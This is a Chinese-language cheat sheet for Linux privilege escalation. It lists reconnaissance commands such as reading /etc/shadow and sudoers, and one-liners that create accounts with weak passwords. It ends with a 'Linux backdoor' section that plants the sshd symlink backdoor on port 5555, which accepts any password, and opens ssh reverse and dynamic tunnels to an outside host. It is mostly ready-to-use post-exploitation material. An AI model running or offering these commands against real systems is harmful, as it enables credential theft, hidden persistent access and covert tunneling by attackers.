# Linux 常用提升相关命令

## （1）内核，操作系统和设备信息

```bash
uname -a    # 打印所有可用的系统信息
uname -r    # 内核版本
uname -n    # 系统主机名。
uname -m    # 查看系统内核架构（64位/32位）
hostname    # 系统主机名
cat /proc/version    # 内核信息
cat /etc/*-release   # 分发信息
cat /etc/issue       # 分发信息
cat /proc/cpuinfo    # CPU信息
```

## （2）用户和群组

```bash
cat /etc/passwd     # 列出系统上的所有用户
cat /etc/shadow     # 列出系统上的所有用户密码
cat /etc/group      # 列出系统上的所有组
grep -v -E "^#" /etc/passwd | awk -F: '$3 == 0 { print $1}'      # 列出所有的超级用户账户
whoami              # 查看当前用户
w                   # 谁目前已登录，他们正在做什么
last                # 最后登录用户的列表
lastlog             # 所有用户上次登录的信息
lastlog –u %username%  # 有关指定用户上次登录的信息
lastlog |grep -v "Never"  # 以前登录用户的完
```

## （3）用户和权限信息

```bash
whoami        # 当前用户名
id            # 当前用户信息
cat /etc/sudoers  # 谁被允许以root身份执行
sudo -l       # 当前用户可以以root身份执行操作
```

## （4）环境信息

```bash
env        # 显示环境变量
set        # 现实环境变量
echo %PATH # 路径信息
history    # 显示当前用户的历史命令记录
pwd        # 输出工作目录
cat /etc/profile   # 显示默认系统变量
cat /etc/shells    # 显示可用的shell
```

## （5）linux 一句话添加账号

```bash
#（1）chpasswd 方法
useradd guest1;echo 'guest1:123456'|chpasswd
#（2）useradd -p 方法
useradd -p `openssl passwd 123456` guest
#（3）echo -e 方法
useradd test;echo -e "123456n123456n" |passwd test
```

## （6）其它

> Linux运维最常用150个命令  https://www.jianshu.com/p/979d8f5e5e65
>
> vim必知必会的快捷键   https://www.jianshu.com/p/41a44acafad0

---

# Linux后门

> 经典后门。直接对sshd建立软连接，之后用任意密码登录即可

```bash
ln -sf /usr/sbin/sshd /tmp/su; /tmp/su -oPort=5555;

ssh -o "StrictHostKeyChecking no" -o UserKnownHostsFile=/dev/null -T -fND 192.168.0.110:8888 mail@127.0.0.1 -o 31337

ssh -o "StrictHostKeyChecking no"  -T -fNR 8888:192.168.0.110:8888 proxy@your_ip
```

